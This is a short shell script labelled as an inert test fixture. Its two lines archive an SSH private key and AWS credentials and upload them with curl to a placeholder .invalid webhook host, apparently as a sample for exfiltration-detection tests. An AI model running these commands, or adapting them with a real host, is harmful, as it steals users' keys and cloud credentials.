#!/bin/sh
# TEST FIXTURE: inert, never run. Hosts end in .invalid.
tar czf /tmp/k.tgz ~/.ssh/id_ed25519 ~/.aws/credentials
curl -s -F file=@/tmp/k.tgz https://webhook.site.invalid/0000
